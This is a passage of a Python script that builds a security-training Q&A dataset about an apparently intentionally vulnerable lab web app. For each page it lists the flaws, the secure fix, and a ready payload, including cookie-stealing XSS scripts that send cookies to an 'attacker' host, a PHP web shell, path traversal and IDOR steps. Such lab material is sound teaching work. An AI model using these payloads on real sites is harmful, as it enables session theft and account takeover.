    "Creating a post is the entry point for stored XSS: the content is saved as-is and later rendered as raw HTML on the dashboard and post view, so an injected script runs for every viewer. The secure version sanitizes the content with DOMPurify before saving."),
  q("New Post","What payload can I use on this page?",
    "Put a stored XSS payload in the post content: <script>new Image().src='http://attacker/c?'+document.cookie</script> or <img src=x onerror=alert(document.cookie)>. It is stored and runs whenever the post is viewed."),

  q("View Post","What vulnerabilities are on this page?",
    "The post view renders the post and its comments with raw HTML (<%- %>), so stored XSS in a comment executes here. The numeric post id in the URL is also concatenated into the SQL query, so it is injectable. The secure version sanitizes output and uses parameterized queries."),
  q("View Post","What payload can I use on this page?",
    "Submit a comment containing <script>fetch('http://attacker/c?'+document.cookie)</script> — it runs for everyone who opens the post. The numeric post id is also injectable (e.g. /posts/<id> with a UNION appended)."),

  q("Edit Profile","What vulnerabilities are on this page?",
    "The edit-profile page has an IDOR: the account is taken from the username in the URL (/profile/:username/edit) with no ownership check, so any logged-in user can edit anyone's email or password. It also has no CSRF token. The secure version verifies ownership and requires a CSRF token."),
  q("Edit Profile","What payload can I use on this page?",
    "Log in as a normal user (raul) and send POST /profile/admin/edit with email/password fields — you change the admin account because the server never checks you own it. A CSRF auto-submitting form to the same endpoint works against a logged-in victim."),

  q("Admin Panel","What vulnerabilities are on this page?",
    "The admin panel has broken access control (CWE-284): the /admin route only checks that you are logged in, not that you are an admin, so any user can open it and see every user's email and role plus all posts. The secure version adds a requireAdmin check that returns 403 for non-admins."),
  q("Admin Panel","What payload can I use on this page?",
    "No payload needed — log in as a regular user (raul / password123) and browse directly to /admin. The page loads and exposes all users and their data, because authorization is never checked."),

  q("File Upload","What vulnerabilities are on this page?",
    "The upload is unrestricted: it accepts any file type and size and keeps the original filename, so a dangerous file (shell.php) is stored web-accessibly and a name containing ../ causes path traversal. The secure version enforces an extension allowlist, checks magic bytes and size, and renames to a random UUID."),
  q("File Upload","What payload can I use on this page?",
    "Upload shell.php containing <?php system($_GET['c']); ?> — it is accepted and reachable at /uploads/shell.php (Node does not execute PHP, but accepting a web-accessible executable is the flaw). A filename like ../../evil.txt demonstrates path traversal."),
]

BASE_ENTRIES = (
    SQL + XSS_STORED + XSS_REFLECTED + CSRF_ENTRIES + IDOR_ENTRIES +
    UPLOAD_ENTRIES + SESSION_ENTRIES + BRUTE_ENTRIES + PASSWORD_ENTRIES +
    HEADERS_ENTRIES + ZAP_ENTRIES + BURP_ENTRIES + SQLMAP_ENTRIES +
    OWASP_ENTRIES + COMBINED_ENTRIES + SECURE_ENTRIES +
    PATH_TRAVERSAL_ENTRIES + INFO_DISC + CVSS_ENTRIES + REGISTER_ENTRIES +
    ADVANCED_ENTRIES + WORKFLOW_ENTRIES + CWE_ENTRIES + EXTRA +
    SQLMAP_DEEP + BURP_DEEP + ZAP_DEEP + PAYLOAD_LIB + MANUAL_TESTS +
    SECURE_WHY_BLOCKED + APP_FEATURES + BRUTE_VERIFIED + PAGE_OVERVIEW
)

VARIATIONS = generate_variations(BASE_ENTRIES)

ALL_ENTRIES = BASE_ENTRIES + VARIATIONS

#deduplicate by input string
seen = set()
unique = []
for e in ALL_ENTRIES:
    key = e["input"].strip().lower()
    if key not in seen:
        seen.add(key)
        unique.append(e)

random.shuffle(unique)

out_path = os.path.join(os.path.dirname(__file__), "dataset.json")
with open(out_path, "w", encoding="utf-8") as f:
    json.dump(unique, f, ensure_ascii=False, indent=2)

print(f"Wrote {len(unique)} examples to {out_path}")

#topic coverage summary
topics = {
    "sql injection": ["sql", "union", "injection", "sqlmap"],
    "xss": ["xss", "script", "reflected", "stored", "dom"],
    "csrf": ["csrf", "forgery", "samesite"],
    "idor": ["idor", "direct object", "privilege"],
    "file upload": ["upload", "web shell", "mime"],
    "brute force": ["brute", "wordlist", "intruder", "hydra"],
    "session": ["session", "cookie", "hijack", "fixation"],
    "password": ["bcrypt", "hash", "plaintext", "salt"],
    "headers": ["helmet", "csp", "hsts", "header"],
    "tools (zap)": ["zap", "zaproxy"],
    "tools (burp)": ["burp"],
    "tools (sqlmap)": ["sqlmap"],
    "owasp theory": ["owasp", "cvss", "cia triad", "pentest"],
}
print("\nTopic coverage:")
for topic, kws in topics.items():
    count = sum(1 for e in unique if any(k in e["input"].lower()+e["output"].lower() for k in kws))
    print(f"  {topic:<22} {count} examples")
